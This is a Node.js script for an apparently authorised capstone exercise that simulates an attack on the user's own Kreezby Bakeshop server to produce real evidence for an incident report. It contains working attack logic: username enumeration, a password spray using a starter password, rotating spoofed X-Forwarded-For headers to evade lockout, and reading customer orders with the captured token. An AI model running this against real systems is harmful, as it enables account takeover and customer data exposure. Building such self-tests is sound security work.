/**
 * Kreezby Bakeshop - Incident Simulation (KZ-IR-2026-001)
 * =======================================================
 * AUTHORIZED SELF-TEST. Run this ONLY against your own Kreezby server
 * (your localhost test instance or your own staging URL). Do not point it
 * at any system you do not own. It is part of the capstone security
 * assignment: it reproduces the "attempted unauthorized access" incident
 * so that the evidence in MongoDB and the server logs is REAL and can be
 * screenshotted, instead of being made-up sample data.
 *
 * What it does, step by step (all against the running server over HTTP):
 *   1. Makes sure a throwaway TEST staff account exists, still on the
 *      starter password "kreezby123" (this is the weak account the
 *      "attacker" breaks into).
 *   2. Username enumeration - tries a list of names with a wrong password
 *      and shows which ones the login treats as real (401 "Invalid
 *      password") vs fake (404 "Account not found").
 *   3. Password spray - tries "kreezby123" on every confirmed account,
 *      sending a different fake X-Forwarded-For address on every request so
 *      the 5-try lockout never triggers (this is the real bug).
 *   4. On the account it breaks into, uses the returned token to read
 *      /api/customer-orders, proving the attacker could see every
 *      customer's order. Prints how many were exposed.
 *   5. Prints a "COPY INTO YOUR REPORT" summary with the real counts and
 *      timestamps from THIS run.
 *
 * Every failed attempt is written by the server to the MongoDB
 * "security_log" collection, so after running you can screenshot that
 * collection in MongoDB Atlas as proof.
 *
 * Usage (server must be running first):
 *   node scripts/incident-sim.js
 *   node scripts/incident-sim.js http://localhost:3000
 *
 * Needs Node 18+ (uses built-in fetch). No extra packages.
 */

const BASE = (process.argv[2] || 'http://localhost:3000').replace(/\/+$/, '');

// The weak test account the attack lands on. Still on the starter password.
const TEST_ACCOUNT = {
  id: 'staff-incident-test',
  name: 'Incident Test Staff',
  username: 'staff_test_incident',
  email: 'incident.test@kreezby.local',
  area: 'Lipa City',
  role: 'Staff',
  temporaryPassword: 'kreezby123',
  active: true,
};

// Names the "attacker" guesses. Some are common staff/admin guesses and the
// login shortcuts baked into the code; the rest are obvious fakes so you can
// see the 404-vs-401 difference. The test account is included.
const GUESS_NAMES = [
  'staff_test_incident', 'headadmin', 'admin', 'administrator', 'marcela_admin',
  'brent_admin', 'ailore_admin', 'manager', 'owner', 'staff', 'cashier',
  'pos', 'kreezby', 'root', 'superadmin',
  'john_doe', 'test_user', 'guest123', 'nobody_here', 'invalid_login',
];

const STARTER_PASSWORD = 'kreezby123';
const WRONG_PASSWORD = 'Wr0ngGuess!2026';

const usedIps = new Set();
function spoofedIp() {
  // A fresh random public-looking address every call, so each request looks
  // like it comes from a different machine and dodges the per-IP lockout.
  let ip;
  do {
    ip = [
      1 + Math.floor(Math.random() * 223),
      Math.floor(Math.random() * 256),
      Math.floor(Math.random() * 256),
      1 + Math.floor(Math.random() * 254),
    ].join('.');
  } while (usedIps.has(ip));
  usedIps.add(ip);
  return ip;
}

async function tryLogin(identity, password) {
  const ip = spoofedIp();
  let res, body;
  try {
    res = await fetch(BASE + '/api/login', {
      method: 'POST',
      headers: { 'Content-Type': 'application/json', 'X-Forwarded-For': ip },
      body: JSON.stringify({ identity, password }),
    });
  } catch (error) {
    return { error: error.message };
  }
  body = await res.json().catch(() => ({}));
  return { status: res.status, body, ip };
}

function stamp(d) {
  // Local time (Asia/Manila style) plus ISO, both from this real run.
  return d.toLocaleString('en-PH', { hour12: true }) + '  (' + d.toISOString() + ')';
}

async function ensureTestAccount() {
  try {
    const res = await fetch(BASE + '/api/accounts', {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({ bucket: 'staff', account: TEST_ACCOUNT }),
    });
    const body = await res.json().catch(() => ({}));
    if (res.ok && body.ok) console.log('  test account created: ' + TEST_ACCOUNT.username);
    else if (res.status === 409) console.log('  test account already exists: ' + TEST_ACCOUNT.username);
    else console.log('  could not create test account (' + (body.error || res.status) + ') - continuing anyway');
  } catch (error) {
    console.log('  could not reach ' + BASE + ' to create the test account: ' + error.message);
  }
}

async function main() {
  console.log('\n=== Kreezby Incident Simulation (KZ-IR-2026-001) ===');
  console.log('Target : ' + BASE);
  console.log('WARNING: run this only against your own test server.\n');

  // Reachability + mongo check with one harmless failed login.
  const probe = await tryLogin('nobody_here', WRONG_PASSWORD);
  if (probe.error) {
    console.log('Cannot reach the server at ' + BASE + '.');
    console.log('Start it first (node server.js) and make sure MongoDB is connected, then re-run.');
    console.log('Reason: ' + probe.error);
    return;
  }
  if (probe.status === 410) {
    console.log('The server is up but MongoDB is NOT connected (login returned 410).');
    console.log('Connect the database first - the attack and the security_log evidence need it.');
    return;
  }

  const started = new Date();
  console.log('Started: ' + stamp(started) + '\n');

  console.log('[1/4] Ensuring the weak test account exists...');
  await ensureTestAccount();

  console.log('\n[2/4] Username enumeration (wrong password on each guess)...');
  const confirmed = [];
  let enumRequests = 0;
  for (const name of GUESS_NAMES) {
    const r = await tryLogin(name, WRONG_PASSWORD);
    enumRequests++;
    if (r.error) { console.log('  ' + name.padEnd(20) + ' request failed: ' + r.error); continue; }
    let verdict;
    if (r.status === 401) { verdict = 'EXISTS  (401 invalid password)'; confirmed.push(name); }
    else if (r.status === 404) { verdict = 'not found (404)'; }
    else if (r.status === 429) { verdict = 'rate-limited (429) - lockout fix may be in place'; }
    else verdict = r.status + ' ' + ((r.body && r.body.error) || '');
    console.log('  ' + name.padEnd(20) + ' ' + verdict);
  }
  console.log('  -> ' + confirmed.length + ' account name(s) confirmed as real.');

  console.log('\n[3/4] Password spray with "' + STARTER_PASSWORD + '" (rotating X-Forwarded-For)...');
  const sprayTargets = confirmed.length ? confirmed : [TEST_ACCOUNT.username];
  let sprayRequests = 0;
  const compromised = [];
  for (const name of sprayTargets) {
    const r = await tryLogin(name, STARTER_PASSWORD);
    sprayRequests++;
    if (r.error) { console.log('  ' + name.padEnd(20) + ' request failed: ' + r.error); continue; }
    if (r.status === 200 && r.body && r.body.ok) {
      console.log('  ' + name.padEnd(20) + ' *** SIGNED IN *** as ' + (r.body.account && r.body.account.accountType));
      compromised.push({ name, token: r.body.token, account: r.body.account });
    } else if (r.status === 429) {
      console.log('  ' + name.padEnd(20) + ' blocked (429) - the lockout fix is working');
    } else {
      console.log('  ' + name.padEnd(20) + ' no access (' + r.status + ')');
    }
  }

  console.log('\n[4/4] Reading data with the stolen session...');
  let ordersExposed = 0;
  let dataAccountUsed = '';
  for (const hit of compromised) {
    if (!hit.token) continue;
    try {
      const res = await fetch(BASE + '/api/customer-orders', { headers: { 'x-kreezby-token': hit.token } });
      const body = await res.json().catch(() => ({}));
      if (res.ok && Array.isArray(body.orders)) {
        if (body.orders.length >= ordersExposed) { ordersExposed = body.orders.length; dataAccountUsed = hit.name; }
        console.log('  ' + hit.name + ' could read /api/customer-orders -> ' + body.orders.length + ' customer order(s) exposed');
      } else {
        console.log('  ' + hit.name + ' order read returned ' + res.status);
      }
    } catch (error) {
      console.log('  ' + hit.name + ' order read failed: ' + error.message);
    }
  }

  const ended = new Date();
  const durationSec = Math.round((ended - started) / 1000);
  const totalRequests = enumRequests + sprayRequests;

  console.log('\n======================================================');
  console.log(' COPY THESE VALUES INTO YOUR INCIDENT REPORT');
  console.log('======================================================');
  console.log(' Incident ID              : KZ-IR-2026-001');
  console.log(' Start time               : ' + stamp(started));
  console.log(' End time                 : ' + stamp(ended));
  console.log(' Duration                 : ' + durationSec + ' second(s)');
  console.log(' Total login requests     : ' + totalRequests);
  console.log(' Failed attempts (logged) : ' + (totalRequests - compromised.length) + '   -> look for these in security_log');
  console.log(' Distinct spoofed IPs used: ' + usedIps.size);
  console.log(' Accounts confirmed real  : ' + (confirmed.join(', ') || '(none besides the test account)'));
  console.log(' Account(s) compromised   : ' + (compromised.map((h) => h.name).join(', ') || '(none)'));
  console.log(' Customer orders exposed  : ' + ordersExposed + (dataAccountUsed ? ' (via ' + dataAccountUsed + ')' : ''));
  console.log('======================================================');
  console.log('\nNow screenshot, in real time:');
  console.log('  1. This terminal output (shows 404 vs 401 and the *** SIGNED IN *** line).');
  console.log('  2. MongoDB Atlas -> database "kreezby" -> collection "security_log",');
  console.log('     filtered by { "event": "login_failed" } - the rows you just generated.');
  console.log('  3. The staff portal: open ' + BASE + '/auth/log_in.html in a browser and');
  console.log('     sign in as ' + TEST_ACCOUNT.username + ' / ' + STARTER_PASSWORD + ', then open the');
  console.log('     Sales List and Stock Level pages (the data the attacker saw).');
  console.log('\nClean-up when done: delete the "' + TEST_ACCOUNT.username + '" staff account,');
  console.log('and (if real customers existed) clear the simulated rows from security_log.\n');
}

main();
